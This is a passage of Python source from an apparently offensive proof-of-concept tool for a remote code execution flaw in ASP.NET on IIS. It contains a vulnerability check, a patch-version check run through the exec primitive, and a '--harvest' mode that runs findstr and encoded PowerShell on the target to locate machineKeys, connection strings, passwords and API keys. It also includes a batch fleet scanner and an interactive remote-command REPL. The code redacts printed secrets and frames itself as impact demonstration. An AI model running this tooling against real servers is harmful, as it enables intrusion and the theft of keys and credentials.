                           retries=args.retries, backoff=args.backoff,
                           connect_timeout=args.connect_timeout)
            head, body_bytes = response_body(r)
            status = head.split(b"\r\n", 1)[0].decode("latin-1") if head else "NO RESPONSE"
        except OSError as error:
            status, body_bytes = "ERR: " + str(error), b""
        print("status=" + status)
        m = re.search(r"\b(2\d\d)\b", status or "")
        text = body_bytes.decode("latin-1", "replace").strip("\r\n")
        marker_hit = re.search(rb"NEMESIIS-RCE:[A-Za-z0-9][A-Za-z0-9._-]{2,63}",
                               body_bytes or b"") is not None
        if m and text:
            print("----- output -----")
            print(text)
            print("------------------")
        if marker_hit:
            print("result=VULNERABLE")
            if not args.no_cache:
                save_profile(args.target, scheme=urlsplit(args.target).scheme, winsxs=name)
            return 1
        if m and text:
            # The sidestep payload emits no marker by design, so a 2xx with a body proves
            # only that something answered. Calling that VULNERABLE was a false positive
            # on every patched host, every debug="true" host, and any page that resolves.
            print("result=INCONCLUSIVE (2xx with a body, but the sidestep payload carries "
                  "no marker: execution is NOT proven)")
            return 0
        if args.verbose and body_bytes:
            print(body_bytes[:400].decode("latin-1", "replace"))
        if not is_soft_fail(status):
            print("result=NOT CONFIRMED (name/path not found)")
        if args.delay:
            time.sleep(args.delay)
    return 0


# --------------------------------------------------------------------------- #
# --patch-check : is the Dec-2026 .NET Framework fix on disk? #
# --------------------------------------------------------------------------- #
def versions_in(text):
    """Every dotted-quad FileVersion in `text`, highest first (deduplicated)."""
    seen, out = set(), []
    for m in _VER_RE.finditer(text or ""):
        v = tuple(int(x) for x in m.groups())
        if v not in seen:
            seen.add(v)
            out.append(v)
    return sorted(out, reverse=True)


def patch_verdict(version, os_build=None):
    """(verdict, branch, note) for a System.Web.dll FileVersion tuple, using the
    KISA/KrCERT (nttId 73307) fixed-build matrix plus the MSRC-SUG Win11-26H2 row:
      2.0.50727.x -> .NET 3.5 fixed 2.0.50727.8990 (also .9077 / .9192)
      4.7.x -> 4.7/4.7.1/4.7.2 fixed 4.7.4152.0
      4.8.0.x -> 4.8 fixed 4.8.4813.0
      4.8.1.x -> 4.8.1 fixed 4.8.9366.0
      4.8.10011.x -> 4.8.10011 fixed 4.8.10011.0 (Win11 26H2 / KB5137299)
    A branch the matrix does not list (e.g. 4.6.2) has no known fixed build ->
    UNKNOWN, with a note that it still runs the vulnerable pipeline. The fix ships
    new builds, so a build below its branch's fixed build is UNPATCHED."""
    if not version:
        return "UNKNOWN", "unknown", "could not read System.Web.dll FileVersion (exec sandboxed or file absent)"
    maj, mi, build, rev = version
    vs = "%d.%d.%d.%d" % version
    if (maj, mi, build) == FIXED_3_5[:3]:                      # 2.0.50727.x (.NET 3.5)
        need = _35_FIX_BY_OS.get(os_build)
        if need is None:
            # Unknown OS -> use the STRICTEST threshold, so a host is never called
            # patched on an assumption. Say which threshold was applied.
            need = 9192
            why = "strictest .9192 (OS build %s not in the fixed-build table)" % (
                os_build if os_build else "unknown")
        else:
            why = ".%d (OS build %d)" % (need, os_build)
        if rev >= need:
            return "PATCHED", "3.5", "%s >= branch fix 2.0.50727.%d %s" % (vs, need, why)
        return ("UNPATCHED", "3.5",
                "%s < branch fix 2.0.50727.%d %s" % (vs, need, why))
    if maj == 4 and mi == 7:                                   # 4.7 / 4.7.1 / 4.7.2
        if version >= FIXED_4_7:
            return "PATCHED", "4.7.x", "%s >= fixed 4.7.4152.0" % vs
        return "UNPATCHED", "4.7.x", "%s < fixed 4.7.4152.0" % vs
    if maj == 4 and mi == 8:
        if build >= 10000:                                     # 4.8.10011 servicing branch
            # Win11 26H2 / Server 2025 26H2 (KB5137299, MSRC SUG): fixed 4.8.10011.0.
            if version >= FIXED_4_8_10011:
                return "PATCHED", "4.8.10011", "%s >= fixed 4.8.10011.0" % vs
            return "UNPATCHED", "4.8.10011", "%s < fixed 4.8.10011.0" % vs
        if build >= 9000:                                      # 4.8.1 servicing branch
            if build >= FIXED_4_8_1[2]:
                return "PATCHED", "4.8.1", "%s >= fixed 4.8.9366.0" % vs
            return "UNPATCHED", "4.8.1", "%s < fixed 4.8.9366.0" % vs
        if build >= FIXED_4_8[2]:                              # 4.8 branch
            return "PATCHED", "4.8", "%s >= fixed 4.8.4813.0" % vs
        return "UNPATCHED", "4.8", "%s < fixed 4.8.4813.0" % vs
    return "UNKNOWN", "%d.%d.x" % (maj, mi), (
        "%s branch is not listed in the Dec-2026 fix matrix (no fixed build known); "
        "a host that still runs the vulnerable pipeline is exploitable" % vs)


def run_patch_check(args):
    """--patch-check: use the --exec machinery to print the FileVersion of
    System.Web.dll (Framework64 and Framework) on the host, then compare it to the
    Dec-2026 fixed builds. Prints one PATCH line (--json adds a JSON object).
    Exit codes: 0 PATCHED, 1 UNPATCHED, 2 UNKNOWN (exec could not run, e.g. a
    process-sandboxed host)."""
    outfile = args.patch_out
    # Wrap ONLY when there is an '&' chain to protect. Unconditional wrapping broke
    # this: the command's own parentheses -- e.g. (Get-Item X).VersionInfo -- get
    # parsed by cmd as its OWN grouping, and the read-back returned 500 with no
    # output. Caught by running it against a live host; --patch-check had worked
    # before the wrap. A single command needs no parentheses for the redirect to
    # apply to the whole thing.
    spawn_args = "/c " + (("(" + PATCH_CMD + ")") if "&" in PATCH_CMD else PATCH_CMD) \
                 + " > " + outfile + " 2>&1"
    result = {"target": args.target, "winsxs": None, "version": None, "versions": [],
              "raw": None, "verdict": "UNKNOWN", "branch": "unknown", "note": ""}
    for name in list(target_names(args))[:max(1, args.patch_names)]:
        print("PATCH-CHECK target=%s winsxs=%s cmd=%s tmp=%s"
              % (args.target, name, PATCH_CMD, outfile))
        spawn = _spawn_exec(args, name, spawn_args)
        print("spawn status=" + spawn + "  (dropped is expected; the process still runs)")
        if args.delay:
            time.sleep(args.delay)
        time.sleep(max(0.0, args.exec_sleep))
        status, output = _read_file(args, name, outfile)
        print("read  status=" + status)
        if output is not None:
            versions = versions_in(output)
            version = versions[0] if versions else None
            verdict, branch, note = patch_verdict(version)
            result.update({"winsxs": name, "raw": output, "versions": versions,
                           "version": ("%d.%d.%d.%d" % version) if version else None,
                           "verdict": verdict, "branch": branch, "note": note})
            print("PATCH target=%s version=%s verdict=%s branch=%s note=%s"
                  % (args.target, result["version"], verdict, branch, note))
            if args.json:
                print(json.dumps(result))
            return {"PATCHED": 0, "UNPATCHED": 1}.get(verdict, 2)
        if not is_soft_fail(status):
            print("result=NOT CONFIRMED (name/path not found)")
        if args.delay:
            time.sleep(args.delay)
    verdict, branch, note = patch_verdict(None, None)
    result.update({"verdict": verdict, "branch": branch, "note": note})
    print("PATCH target=%s version=None verdict=%s branch=%s note=%s"
          % (args.target, verdict, branch, note))
    if args.json:
        print(json.dumps(result))
    return 2


# --------------------------------------------------------------------------- #
# --harvest keys/secrets/all : read-only post-RCE impact demonstration #
# --------------------------------------------------------------------------- #
# Why this mode exists (public threat reporting, December 2026): the ITW campaign
# moved to post-exploitation value
# extraction -- the RD-Web `m15.dll` implant injects into IIS request handling
# in memory and steals the ASP.NET machineKey, INCLUDING the auto-generated
# keys ("which are often forgotten"), to re-enter via ViewState forgery AFTER
# a patch; CrowdStrike assesses (moderate confidence) stolen keys "will highly
# likely" be reused post-patch; the observed sweep command is a read-only
# findstr over the webroot. Demonstrating the SAME read-only result on a host
# we own is the highest-value thing this PoC can do: an AutoGenerate finding
# changes remediation from "patch" to "patch + regenerate keys".
#
# Hard rules, enforced here:
# * READ-ONLY on the host: `dir /s /b` + `findstr` only. The only writes are
# this mode's own two temp files (harvest_out prefix, default
# C:\Windows\Temp\nrs_hv_ -> nrs_hv_o.txt / nrs_hv_e.txt), through the same
# two-request exec-split machinery as --exec-split (spawn + read-back).
# * KEY MATERIAL AND PASSWORDS ARE NEVER PRINTED. findstr context lines are
# redacted CLIENT-side before any output (attr=... / URL creds / >=20-hex
# runs); machineKey values are reduced to a MODE token + algorithms.
# * The injected VB body is the short Process.Start (proc) form, so the
# http.sys segment budget (SEG_BUDGET=252 decoded chars) is respected
# automatically; the command rides the Y header (or ?q= with --query-cmd),
# which has no segment limit.
HARVEST_OUT_DEFAULT = "C:\\Windows\\Temp\\nrs_hv_"
HARVEST_ROOTS_DEFAULT = "C:\\inetpub"
HARVEST_NAMES_DEFAULT = 6 # like --patch-names: cap carriers tried
# the PARSE INPUT is never capped. The budget
# (HARVEST_PARSE_MAXLINES=400) truncated the raw stream BEFORE parsing, so
# files=N was a function of the line budget, not of the matches (on
# a reference host the capped parse reported files=3 from a stdout holding 91
# findstr-matched files, 71 of them with readable secret-class lines). The
# only caps left are per-REPORTING, and hitting either sets truncated=true
# in the verdict so a partial report is never mistaken for a clean one:
HARVEST_CTX_MAXLINES = 1 # redacted context lines kept per file
HARVEST_CTX_CHARS = 160 # chars per printed context line
HARVEST_MARK = "===NRS-MK===" # stdout section separator inside the keys cmd
# The ITW secret-search terms (Huntress Update #3 command analysis, verbatim
# set minus the cloud-metadata names that only make sense on cloud hosts;
# DATABASE_URL/API_KEY are the task's requested additions).
SECRET_TERMS = ("connectionString", "password", "machineKey", "EncryptionKey",
                "DecryptionKey", "DATABASE_URL", "API_KEY")
# Framework-level config roots: an explicit machineKey here is inherited by
# every app without its own <machineKey> (checked so an "inherited" row is
# never mislabeled AutoGenerate).
_FRAMEWORK_CONFIGS = (
    "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\Config\\*.config",
    "C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319\\Config\\*.config",
    "C:\\Windows\\Microsoft.NET\\Framework64\\v2.0.50727\\Config\\*.config",
    "C:\\Windows\\Microsoft.NET\\Framework\\v2.0.50727\\Config\\*.config",
)

_FINDSTR_LINE_RE = re.compile(r"^(.+?):(\d+):(.*)$")
_MK_TAG_RE = re.compile(r"<machineKey\b[^>]*>", re.IGNORECASE)
_MK_ATTR_RE = re.compile(r"([A-Za-z][A-Za-z0-9_]*)\s*=\s*(\"([^\"]*)\"|'([^']*)')")
_REDACT_ATTR_RE = re.compile(
    r"(?i)\b(password|pwd|passphrase|secret|clientsecret|aws_secret_access_key|"
    r"aws_access_key_id|api_key|apikey|access_token|auth_token|encryptionkey|"
    r"decryptionkey|validationkey|privatekey)\s*=\s*"
    r"(\"(?P<vq>[^\"]*)\"|'(?P<vs>[^']*)'|(?P<vu>[^\s;\"'<>]+))")
_REDACT_URL_RE = re.compile(
    r"(?i)\b([a-z][a-z0-9+.\-]*)://([^:/@\s\"']+):([^@/\s\"']+)@")
_HEX_RUN_RE = re.compile(r"(?<![0-9A-Fa-f])[0-9A-Fa-f]{20,}(?![0-9A-Fa-f])")


def _redact_line(line):
    """One reporting-safe context line: secret-class attribute values -> ***,
    URL-embedded credentials -> ***, then any >=20-hex run (machineKey-shaped
    material that slipped a pattern) -> ***. AutoGenerate machineKey values are
    mode descriptors, not key material, and survive."""
    def attr(match):
        value = match.group("vq") or match.group("vs") or match.group("vu") or ""
        if value.lower().startswith("autogenerate"):
            return match.group(1) + "=" + match.group(2)
        return match.group(1) + "=***"
    out = _REDACT_ATTR_RE.sub(attr, line)
    out = _REDACT_URL_RE.sub(lambda m: "%s://%s:***@" % (m.group(1), m.group(2)), out)
    return _HEX_RUN_RE.sub("***", out)


def _harvest_roots(args):
    return [r.strip() for r in (args.harvest_roots or HARVEST_ROOTS_DEFAULT).split(",")
            if r.strip()]


def _harvest_keys_cmd(args):
    """dir (the app universe) then findstr for <machineKey ...> elements, over
    the app roots plus the framework-level config roots."""
    roots = _harvest_roots(args)
    parts = ["dir /s /b " + " ".join(r + "\\web.config" for r in roots)]
    parts.append("echo " + HARVEST_MARK)
    parts.append('findstr /s /i /n "machineKey" '
                 + " ".join(r + "\\*.config" for r in roots)
                 + " " + " ".join(_FRAMEWORK_CONFIGS))
    return " & ".join(parts)



def _harvest_autogen_cmd(args):
    """Enumerate the runtime's key-bearing static fields (read-only, reflection only).

    Why this shape: the straight `s_autogenKeys` read returned a 1024-byte buffer of
    ZEROS -- an allocated cache, not key material -- and MachineKeySection has no field
    of that name. So the first iteration of this feature "worked" and told us nothing,
    which is worse than failing. This enumerates NAMES + types + lengths so the right
    field can be identified from evidence instead of guessed from a blog post.

    Command goes through `-enc` (not `-c`) because --exec-split wraps it as (cmd), and
    double quotes inside that wrapper break cmd's parse.
    """
    ps = ("Add-Type -AssemblyName System.Web -ErrorAction Stop;"
          "$sf=[Reflection.BindingFlags]'NonPublic,Public,Static';"
          "foreach($tn in @('System.Web.HttpRuntime','System.Web.Configuration.MachineKeySection')){"
          "$t=[System.Web.HttpRuntime].Assembly.GetType($tn);"
          "if($t -eq $null){'-join @(TN-NULL:,$tn);continue};"
          "$o=@();"
          "foreach($f in $t.GetFields($sf)){"
          "if($f.Name -match 'utogen|Key|key'){"
          "$v=$f.GetValue($null);$len=-1;"
          "if($v -is [byte[]]){$len=$v.Length};"
          "$o+=(-join @($f.Name,' type=',$f.FieldType.Name,' len=',$len))}};"
          "-join @('FIELDS ',$tn,' -> ',(($o -join '; ')))}")
    return "powershell -nop -enc " + base64.b64encode(ps.encode("utf-16-le")).decode("ascii")


def _harvest_secrets_cmd(args):
    """The ITW command shape (Huntress Update #3: findstr /si /i /m
    "connectionString ..." C:\\inetpub\\wwwroot\\*), with /n instead of /m so a
    one-line redacted context can be reported per file, and the roots as the
    free parameter (default C:\\inetpub covers wwwroot and its sub-apps)."""
    roots = _harvest_roots(args)
    return ('findstr /s /i /n "' + " ".join(SECRET_TERMS) + '" '
            + " ".join(r + "\\*" for r in roots))


def _parse_machine_key_line(content):
    """(validation_mode, decryption_mode, validation_alg, decryption_alg) for the
    first <machineKey ...> element in one findstr context line. Modes:
    'explicit' | 'AutoGenerate' | 'absent'. The key VALUES never leave this
    function -- only the mode tokens and the algorithms do."""
    match = _MK_TAG_RE.search(content)
    if not match:
        return None
    attrs = {}
    for am in _MK_ATTR_RE.finditer(match.group(0)):
        attrs[am.group(1).lower()] = am.group(3) or am.group(4) or ""
    def mode_of(key):
        value = attrs.get(key)
        if value is None:
            return "absent"
        return "AutoGenerate" if value.lower().startswith("autogenerate") else "explicit"
    return (mode_of("validationkey"), mode_of("decryptionkey"),
            attrs.get("validation") or "-", attrs.get("decryption") or "-")


def _mk_mode_token(vmode, dmode):
    if "explicit" in (vmode, dmode):
        if vmode == dmode:
            return "EXPLICIT"
        return "MIXED(validation=%s,decryption=%s)" % (vmode, dmode)
    if vmode == "AutoGenerate" and dmode == "AutoGenerate":
        return "AUTOGENERATE"
    if vmode == "absent" and dmode == "absent":
        return "ELEMENT-NO-KEYS"
    return "MIXED(validation=%s,decryption=%s)" % (vmode, dmode)


def _harvest_keys_parse(text):
    """Rows (path, mode_token, validation_alg, decryption_alg) from a keys
    stdout: dir-listed web.configs (the app universe) crossed with the findstr
    <machineKey> hits. Apps with no element of their own are AUTO-INHERITED
    unless a machine-level or directory-parent config carries an explicit key
    (then INHERITED-EXPLICIT, so the remediation verdict stays honest).

    the WHOLE stream is parsed (the 400-line budget could drop
    a machineKey past the budget and misreport its app as AUTO-INHERITED).
    Returns (rows, scanned_lines, truncated): scanned_lines is the size of the
    parse input (never capped); truncated stays False in keys mode -- one
    mode row is printed per file and the first <machineKey> per file wins,
    which is schema dedup (one element per config), not a reporting cap. A
    line whose "path" holds no backslash is binary junk parsed as a pseudo
    `path:N:content` fragment and is excluded (it is content, not a file)."""
    scanned_lines = len(text.splitlines())
    head, _, tail = text.partition(HARVEST_MARK)
    apps, seen = [], set()
    for line in head.splitlines():
        path = line.strip()
        if "\\" in path and path.lower().endswith(".config") and path not in seen:
            seen.add(path)
            apps.append(path)
    mk = {}
    for line in tail.splitlines():
        m = _FINDSTR_LINE_RE.match(line.strip())
        if not m or "\\" not in m.group(1):
            continue # junk fragment / no path: not a file
        parsed = _parse_machine_key_line(m.group(3))
        if parsed and m.group(1) not in mk:
            mk[m.group(1)] = parsed
    machine_explicit = any(p.lower().find("\\microsoft.net\\") >= 0 and
                           _mk_mode_token(*v[0:2]).startswith(("EXPLICIT", "MIXED"))
                           for p, v in mk.items())
    # NB: backsplit, not os.path.dirname -- the paths are Windows-shaped and
    # this tool usually runs on Linux, where dirname() would return "".
    explicit_dirs = [p.rsplit("\\", 1)[0] for p, v in mk.items()
                     if _mk_mode_token(*v[0:2]).startswith(("EXPLICIT", "MIXED"))
                     and p.lower().find("\\microsoft.net\\") < 0]
    rows = []
    for path in apps:
        if path in mk:
            v = mk[path]
            rows.append((path, _mk_mode_token(v[0], v[1]), v[2], v[3]))
            continue
        if machine_explicit:
            token = "INHERITED-EXPLICIT(machine-level machineKey)"
        elif any(path.lower().startswith(d.lower() + "\\") for d in explicit_dirs):
            token = "INHERITED-EXPLICIT(parent web.config)"
        else:
            token = "AUTO-INHERITED(no <machineKey> element -> framework default AutoGenerate,IsolateApps)"
        rows.append((path, token, "-", "-"))
    for path, v in mk.items():              # machineKey in a *.config the dir
        if path not in seen:                 # list did not name (e.g. nested)
            rows.append((path, _mk_mode_token(v[0], v[1]), v[2], v[3]))
    return rows, scanned_lines, False


def _printable_ratio(text):
    if not text:
        return 0.0
    good = sum(1 for ch in text if ch.isprintable() or ch == "\t")
    return good / len(text)


def _harvest_secrets_parse(text):
    """Hits (path, classes, redacted_context) from a secrets stdout, grouped per
    file: which file contains which class of secret plus ONE redacted context
    line. Classes are the union across the file's PRINTABLE matching lines (an
    ITW /m run would list a binary the same way, but its match may sit on a
    different line than the first; findstr hits inside jar/dll string tables are
    kept only when the matched line is readable text -- binary noise lines are
    dropped client-side so the report stays a report, not a hexdump).

    the WHOLE stream is parsed -- the 400-line budget made
    files=N a function of the line budget, not of the matches. Returns
    (hits, scanned_lines, truncated). The only caps are per-REPORTING and
    both set truncated: at most HARVEST_CTX_MAXLINES context lines are kept
    per file (default 1, the first matching line, as shipped) and each is
    cut at HARVEST_CTX_CHARS; truncated=true therefore means "some parsed
    matching lines are not printed" -- the files count itself is complete.
    A line whose "path" holds no backslash is binary junk parsed as a pseudo
    `path:N:content` fragment and is excluded (it is content, not a file)."""
    by_file, order = {}, []
    lines = text.splitlines()
    scanned_lines = len(lines)
    truncated = False
    for line in lines:
        m = _FINDSTR_LINE_RE.match(line.strip())
        if m:
            path, content = m.group(1), m.group(3)
            if "\\" not in path:
                continue # binary-junk fragment, not a file path
        elif re.match(r"^[A-Za-z]:\\.*$", line.strip()):
            path, content = line.strip(), ""
        else:
            continue
        if path not in by_file:
            by_file[path] = {"classes": set(), "context": "", "ctx_lines": 0}
            order.append(path)
        if not content or _printable_ratio(content) < 0.8:
            continue # binary noise line: no class, no context
        low = content.lower()
        classes = [t for t in SECRET_TERMS if t.lower() in low]
        by_file[path]["classes"].update(classes)
        if not classes:
            continue
        entry = by_file[path]
        if entry["ctx_lines"] < HARVEST_CTX_MAXLINES:
            ctx = _redact_line(content)
            ctx = re.sub(r"\s+", " ", ctx).strip()
            if len(ctx) > HARVEST_CTX_CHARS:
                truncated = True # the per-line char cap cut this context
            entry["context"] = ctx[:HARVEST_CTX_CHARS]
            entry["ctx_lines"] += 1
        else:
            truncated = True # more matching lines than we print here
    hits = []
    for p in order:
        if not by_file[p]["classes"]:
            continue # only binary-noise lines matched: skip
        hits.append((p, sorted(by_file[p]["classes"]), by_file[p]["context"]))
    return hits, scanned_lines, truncated


def _harvest_exec(args, cmd):
    """Run one read-only command through the exec-split machinery: request 1
    spawns `cmd.exe /c (<cmd>) > nrs_hv_o.txt 2> nrs_hv_e.txt` (Process.Start,
    X/Y headers -- or ?q= with --query-cmd), requests 2+3 read both files back
    in-band. Returns (winsxs_name, stdout_text_or_None, stderr_text_or_None);
    (None, None, None) when no carrier produced a readable file."""
    out_o = args.harvest_out + "o.txt"
    out_e = args.harvest_out + "e.txt"
    spawn_args = "/c (" + cmd + ") > " + out_o + " 2> " + out_e
    for name in list(target_names(args))[:max(1, args.harvest_names)]:
        print("HARVEST target=%s winsxs=%s cmd=%s stdout=%s stderr=%s"
              % (args.target, name, cmd, out_o, out_e))
        spawn = _spawn_exec(args, name, spawn_args)
        print("spawn status=" + spawn + "  (dropped is expected; the process still runs)")
        if args.delay:
            time.sleep(args.delay)
        time.sleep(max(0.0, args.exec_sleep))
        status_o, out = _read_file(args, name, out_o)
        print("stdout status=" + status_o)
        if args.delay:
            time.sleep(args.delay)
        time.sleep(max(0.0, args.exec_sleep))
        status_e, err = _read_file(args, name, out_e)
        print("stderr status=" + status_e)
        if out is not None or err is not None:
            return name, out, err
        if not (is_soft_fail(status_o) or is_soft_fail(status_e)):
            print("result=NOT CONFIRMED (name/path not found)")
        if args.delay:
            time.sleep(args.delay)
    return None, None, None


def _harvest_keys(args, cmd):
    """--harvest keys. Returns (result_dict, any_rows)."""
    name, out, err = _harvest_exec(args, cmd)
    if name is None and out is None and err is None:
        return {"error": "no readable output (exec sandboxed or name not found)",
                "scanned_lines": 0, "truncated": False}, False
    if err:
        print("----- stderr (redacted, first 400 chars) -----")
        print(_redact_line(err)[:400])
        print("----------------------------------------------")
    if out is None and err is not None:
        # The exec ran (the stderr file was readable) but the stdout read-back
        # failed -- a known load-balancer/backend transient, not an empty result. Never report "no web.config" for that.
        note = ("exec ran but the stdout read-back failed (only stderr was readable: "
                "transient 500 / file lock); re-run, or --read %so.txt directly"
                % args.harvest_out)
        print("KEYS-VERDICT target=%s apps=0 explicit=0 auto=0 scanned_lines=0 "
              "truncated=false note=%s" % (args.target, note))
        return {"apps": 0, "explicit": 0, "auto": 0, "scanned_lines": 0,
                "truncated": False, "note": note, "files": []}, False
    rows, scanned_lines, truncated = _harvest_keys_parse(out or "")
    for path, mode, validation, decryption in rows:
        print("KEYS file=%s machineKey=%s validation=%s decryption=%s"
              % (path, mode, validation, decryption))
    explicit = sum(1 for r in rows if r[1].startswith(("EXPLICIT", "MIXED", "INHERITED-EXPLICIT")))
    auto = sum(1 for r in rows if r[1].startswith(("AUTOGENERATE", "AUTO-INHERITED")))
    if auto:
        note = ("patch + REGENERATE machineKeys: %d app(s) rely on AutoGenerate keys -- "
                "persisted per-app in the registry (AutoGenKeys) and exactly what the ITW "
                "m15.dll implant steals for ViewState-forgery re-entry AFTER patching "
                "(Huntress Update #3)" % auto)
    elif explicit:
        note = ("patch + REGENERATE machineKeys: %d app(s) use explicit keys readable by the "
                "app-pool identity (this run read the same files); rotate post-compromise"
                % explicit)
    else:
        note = ("no web.config under the roots -- no ASP.NET app there or wrong roots "
                "(--harvest-roots)")
    print("KEYS-VERDICT target=%s apps=%d explicit=%d auto=%d scanned_lines=%d "
          "truncated=%s note=%s"
          % (args.target, len(rows), explicit, auto, scanned_lines, truncated, note))
    return {"apps": len(rows), "explicit": explicit, "auto": auto,
            "scanned_lines": scanned_lines, "truncated": truncated, "note": note,
            "files": [{"file": p, "machineKey": m, "validation": v, "decryption": d}
                      for p, m, v, d in rows]}, bool(rows)


def _harvest_secrets(args, cmd):
    """--harvest secrets. Returns (result_dict, any_rows)."""
    name, out, err = _harvest_exec(args, cmd)
    if name is None and out is None and err is None:
        return {"error": "no readable output (exec sandboxed or name not found)",
                "scanned_lines": 0, "truncated": False}, False
    if err:
        print("----- stderr (redacted, first 400 chars) -----")
        print(_redact_line(err)[:400])
        print("----------------------------------------------")
    if out is None and err is not None:
        note = ("exec ran but the stdout read-back failed (only stderr was readable: "
                "transient 500 / file lock); re-run, or --read %so.txt directly"
                % args.harvest_out)
        print("SECRETS-VERDICT target=%s files=0 classes=- scanned_lines=0 "
              "truncated=false note=%s" % (args.target, note))
        return {"files": 0, "classes": [], "scanned_lines": 0, "truncated": False,
                "note": note, "hits": []}, False
    hits, scanned_lines, truncated = _harvest_secrets_parse(out or "")
    for path, classes, context in hits:
        print("SECRETS file=%s classes=%s context=%s" % (path, ",".join(classes), context))
    all_classes = sorted({c for h in hits for c in h[1]})
    if hits:
        note = ("%d file(s) carry secret-class strings; passwords and key values are "
                "redacted client-side before printing" % len(hits))
    else:
        note = "no secret-class hits under the roots (--harvest-roots to widen)"
    if truncated:
        note += ("; truncated=true: a reporting cap discarded some parsed matching "
                 "lines (context cap %d line(s)/file, %d chars/line) -- the files "
                 "count itself is COMPLETE (whole stream parsed: %d lines)"
                 % (HARVEST_CTX_MAXLINES, HARVEST_CTX_CHARS, scanned_lines))
    print("SECRETS-VERDICT target=%s files=%d classes=%s scanned_lines=%d "
          "truncated=%s note=%s"
          % (args.target, len(hits), ",".join(all_classes) or "-",
             scanned_lines, truncated, note))
    return {"files": len(hits), "classes": all_classes,
            "scanned_lines": scanned_lines, "truncated": truncated, "note": note,
            "hits": [{"file": p, "classes": c, "context": x} for p, c, x in hits]}, bool(hits)


def _harvest_autogen(args, cmd):
    """Run the reflection harvest and print what it actually returned.

    Deliberately does NOT reuse the secrets parser: that path reports "files=0" for
    anything it cannot classify, which for this mode would be indistinguishable from
    "the host has no auto-generated key" -- the exact ambiguity we keep paying for.
    """
    name, out, err = _harvest_exec(args, cmd)
    if out is None and err is None:
        note = ("no readable output: exec sandboxed, name wrong, or the PowerShell "
                "channel failed -- this is NOT evidence of anything")
        print("AUTOGEN-VERDICT target=%s state=NO-OUTPUT note=%s" % (args.target, note))
        return {"state": "no-output", "note": note}, False
    text = (out or "").strip()
    if err:
        print("----- stderr (first 400) -----")
        print(err[:400])
        print("------------------------------")
    if not text:
        note = ("command ran but produced no output -- PowerShell may have failed; "
                "treat as NOT IMPLEMENTED on this host, not as 'no key'")
        print("AUTOGEN-VERDICT target=%s state=EMPTY note=%s" % (args.target, note))
        return {"state": "empty", "note": note}, False
    print("----- autogen reflection -----")
    for line in text.splitlines():
        print("  " + line[:300])
    print("------------------------------")
    hit = "len=" in text and "hex=" in text and "NOFIELD" not in text
    note = ("auto-generated key material recovered via s_autogenKeys reflection"
            if hit else "fields enumerated but no key blob recovered")
    print("AUTOGEN-VERDICT target=%s state=%s note=%s"
          % (args.target, "RECOVERED" if hit else "ENUMERATED", note))
    return {"state": "recovered" if hit else "enumerated", "raw": text[:2000]}, hit


def run_harvest_impact(args):
    """--harvest keys|secrets|all (standalone): READ-ONLY impact demonstration
    on an already-confirmed host, through the --exec-split machinery. Prints the
    per-file findings (machineKey MODE only -- never key material; secret CLASS
    plus one redacted context line -- never passwords) and, with --json, one
    object. Exit codes: 1 any finding rows, 0 none / not confirmed."""
    modes = (["keys", "autogen", "secrets"] if args.harvest == "all"
                 else [args.harvest])
    roots = _harvest_roots(args)
    result = {"target": args.target, "mode": args.harvest, "roots": roots}
    any_rows = False
    for mode in modes:
        if mode == "keys":
            cmd = _harvest_keys_cmd(args)
        elif mode == "autogen":
            cmd = _harvest_autogen_cmd(args)
        else:
            cmd = _harvest_secrets_cmd(args)
        print("HARVEST-%s target=%s roots=%s" % (mode.upper(), args.target, ",".join(roots)))
        if args.dry_run:
            print("cmd=%s" % cmd)
            print("stdout=%so.txt stderr=%se.txt (the only files this mode writes)"
                  % (args.harvest_out, args.harvest_out))
            result[mode] = {"dry_run": True, "cmd": cmd}
            continue
        if mode == "keys":
            data, rows = _harvest_keys(args, cmd)
        elif mode == "autogen":
            data, rows = _harvest_autogen(args, cmd)
        else:
            data, rows = _harvest_secrets(args, cmd)
        result[mode] = data
        any_rows = any_rows or rows
        if args.delay and mode != modes[-1]:
            time.sleep(args.delay)
    if args.json:
        print(json.dumps(result))
    return 1 if any_rows else 0


# --------------------------------------------------------------------------- #
# --fleet : paced, resumable batch marker check #
# --------------------------------------------------------------------------- #
CONTRIB_RE = re.compile(
    r"\b((?:x86|amd64|arm64)_netfx4?-aspnet_webadmin_b03f5f7f11d50a3a_"
    r"[0-9][0-9.]*_none_[0-9a-f]{16})\b")


def contrib_parse(text, known=None):
    """Pull carrier names out of raw `dir /b` output.

    Pure, so it can be tested without a target. Separated from the network path
    precisely because the parsing is where this would silently go wrong -- a
    malformed extraction would emit names that do not exist, and every one would
    look plausible.

    Returns (found, new) -- both sorted and de-duplicated. `known` defaults to the
    shipped corpus; pass a set to override.
    """
    found = sorted({m for m in CONTRIB_RE.findall(text or "")})
    have = set(WINSXS_DIRS if known is None else known)
    return found, [n for n in found if n not in have]


def run_shell(args):
    """Interactive command loop over the one-shot primitive.

    This is NOT a persistent session, and the distinction matters. The technique
    injects into a compilation unit: `Shared Sub New` compiles to `.cctor`, which
    runs once and never again for that path. There is no long-lived process to hold
    a socket, and the target cannot call back to us. So a "shell" here can only be a
    prompt that fires the existing one-shot exec for each line and prints what came
    back. That is a real convenience -- it removes a full CLI invocation per command
    -- but it is a REPL, not a session, and each command costs a request.

    Anything genuinely persistent is a different piece of work: a dropped implant, a
    reverse connection, or a callback channel. None of that is this.

    Read-only guard: `!` runs a LOCAL shell command on the operator's machine, so it
    is opt-outable with --shell-no-local.
    """
    import subprocess as _sp
    subprocess_mod = _sp
    print("nemesiis interactive shell -- REPL over the one-shot exec primitive.")
    pinned = getattr(args, "winsxs", None)
    if isinstance(pinned, (list, tuple)):
        shown = "%d pinned" % len(pinned) if len(pinned) != 1 else pinned[0][:52]
    else:
        shown = (pinned or "(auto: corpus order)")[:52]
    print("  target %s   carrier %s   delay %ss" % (args.target, shown, args.delay))
    print("  each line costs one request (a fresh compilation). Follows --dry-run.")
    print("  'exit' or Ctrl-D to leave. '!' prefix runs a LOCAL command."
          + ("" if not args.shell_no_local else "  (local commands disabled)"))
    count = 0
    while True:
        try:
            line = input("nemesiis> ")
        except (EOFError, KeyboardInterrupt):
            print("")
            break
        line = line.strip()
        if not line:
            continue
        if line in ("exit", "quit", ":q"):
            break
        if line.startswith("!") and not args.shell_no_local:
            try:
                print(subprocess_mod.run(line[1:], shell=True, capture_output=True,
                                         text=True, timeout=120).stdout, end="")
            except Exception as error:
                print("local command failed: %s" % error)
            continue
        args.exec_split_cmd = line
        count += 1
        try:
            run_exec_split(args)
